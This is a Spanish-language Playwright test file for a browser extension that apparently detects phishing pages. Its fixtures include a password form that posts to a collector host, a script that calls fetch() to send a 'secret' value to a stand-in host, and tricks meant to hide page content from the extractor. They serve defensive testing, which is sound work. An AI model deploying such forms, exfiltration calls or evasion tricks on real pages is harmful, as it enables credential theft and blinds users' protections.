// Prueba en un Chromium real: abre cada página de ejemplo, extrae el DOM y la analiza.
// La red está simulada: solo se sirve el HTML local y todo lo demás se bloquea.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { chromium } from 'playwright';
import { analizarPagina } from '../ext/src/analizar.js';
import { extraerPagina, textoDelEnlace } from '../ext/src/extraer-pagina.js';
import { datos } from './unitarias/datos.js';

const leer = (ruta) => readFileSync(new URL(`./fixtures/${ruta}`, import.meta.url), 'utf8');
const casos = JSON.parse(leer('casos.json'));
const conFicticias = { ...datos, marcas: [...datos.marcas, ...JSON.parse(leer('marcas-ficticias.json'))] };

let navegador;
before(async () => { navegador = await chromium.launch(); });
after(async () => { await navegador?.close(); });

async function extraer(url, html) {
  const contexto = await navegador.newContext();
  const direccion = new URL(url).href;
  await contexto.route('**/*', (ruta) => (ruta.request().url() === direccion
    ? ruta.fulfill({ contentType: 'text/html; charset=utf-8', body: html })
    : ruta.abort()));
  const pagina = await contexto.newPage();
  await pagina.goto(direccion, { waitUntil: 'domcontentloaded' });
  const crudo = await pagina.evaluate(extraerPagina);
  await contexto.close();
  return crudo;
}

for (const caso of casos) {
  test(`${caso.nombre} → ${caso.nivel}`, async () => {
    const r = analizarPagina(await extraer(caso.url, leer(`paginas/${caso.nombre}.html`)), conFicticias);
    const obtenidas = r.senales.map((s) => s.id).sort();
    assert.deepEqual(obtenidas, [...caso.senales].sort(), `puntaje ${r.puntaje}`);
    assert.equal(r.nivel.id, caso.nivel, `puntaje ${r.puntaje}`);
    assert.equal(r.senales.reduce((t, s) => t + s.aporte, r.ajuste?.puntos ?? 0), r.puntaje);
  });
}

test('el extractor no ejecuta código de la página ni cambia el DOM', async () => {
  const html = '<title>x</title><form action="/a"><input type="password"></form><script>window.contador = 0;</script>';
  const contexto = await navegador.newContext();
  await contexto.route('**/*', (r) => r.fulfill({ contentType: 'text/html', body: html }));
  const pagina = await contexto.newPage();
  await pagina.goto('https://sitio.example/');
  const antes = await pagina.content();
  await pagina.evaluate(extraerPagina);
  assert.equal(await pagina.content(), antes);
  await contexto.close();
});

test('el texto de un enlace repetido es el que parece una dirección', async () => {
  const contexto = await navegador.newContext();
  const html = '<a href="https://destino.example/x">Haz clic aquí</a><a href="https://destino.example/x">www.mi-banco.example</a>';
  await contexto.route('**/*', (ruta) => ruta.fulfill({ contentType: 'text/html', body: html }));
  const pagina = await contexto.newPage();
  await pagina.goto('https://sitio.example/');
  assert.equal(await pagina.evaluate(textoDelEnlace, 'https://destino.example/x'), 'www.mi-banco.example');
  await contexto.close();
});

test('se anotan los terceros, también los pedidos por código, y solo su origen', async () => {
  const contexto = await navegador.newContext();
  const html = `<script src="https://cdn.tercero.example/ruta/a.js?usuario=1"></script><script src="/propio.js"></script>
    <script>fetch('https://api.escondido.example/enviar?dato=secreto').catch(() => {});</script>
    <p>${'palabra '.repeat(8000)}</p><div>Cartel del final</div>`;
  await contexto.route('**/*', (ruta) => (ruta.request().url() === 'https://sitio.example/'
    ? ruta.fulfill({ contentType: 'text/html', body: html })
    : ruta.fulfill({ contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: '' })));
  const pagina = await contexto.newPage();
  await pagina.goto('https://sitio.example/', { waitUntil: 'networkidle' });
  const { recursos, texto } = await pagina.evaluate(extraerPagina);
  const resumen = recursos.map((r) => `${r.tipo} ${r.url}`).sort();
  assert.deepEqual(resumen, ['pedido https://api.escondido.example/', 'script https://cdn.tercero.example/']);
  assert.ok(texto.length <= 30000);
  assert.ok(texto.endsWith('Cartel del final'));
  await contexto.close();
});

test('una página enorme se analiza en pocos segundos', async () => {
  const html = `<title>grande</title>${'<div><a href="/x">enlace de ejemplo.com</a><input name="a"><p>texto texto texto</p></div>'.repeat(8000)}`;
  const inicio = performance.now();
  const r = analizarPagina(await extraer('https://sitio-grande.example/', html), datos);
  assert.equal(r.analizable, true);
  assert.ok(performance.now() - inicio < 8000, `${Math.round(performance.now() - inicio)} ms`);
});

// Cada caso es una forma de dejar ciega a la extensión que apareció al auditar el extractor.
const CLAVE = '<form action="https://colector-datos.top/p.php"><input type="password" name="clave"></form>';
const veClave = (r) => r.formularios.some((f) => f.campos.some((c) => c.tipo === 'password'));

test('un "input" que no es de HTML no detiene la lectura', async () => {
  const r = await extraer('https://sitio.example/', `${CLAVE}<script>
    for (const nombre of ['input', 'textarea']) document.body.prepend(document.createElementNS('http://www.w3.org/2000/svg', nombre));
  </script>`);
  assert.ok(veClave(r));
});

test('un "body" o un "title" falsos no esconden el contenido', async () => {
  const r = await extraer('https://sitio.example/', `<title>PayPal</title><p>Tu cuenta será suspendida</p><script>
    for (const nombre of ['body', 'title']) document.head.prepend(document.createElementNS('http://www.w3.org/2000/svg', nombre));
  </script>`);
  assert.equal(r.titulo, 'PayPal');
  assert.match(r.texto, /cuenta será suspendida/);
});

test('cientos de campos de relleno no esconden el de la contraseña', async () => {
  for (const relleno of ['<input type="hidden">', '<input type="text" style="display:none">']) {
    const r = await extraer('https://sitio.example/', `<form>${relleno.repeat(400)}</form>${CLAVE}`);
    assert.ok(veClave(r), relleno);
  }
});

test('decenas de scripts de relleno no esconden el último', async () => {
  const r = await extraer('https://sitio.example/', `${'<script>var a = 1;</script>'.repeat(80)}<script>var marca = "final";</script>`);
  assert.ok(r.scripts.some((s) => s.includes('final')));
});
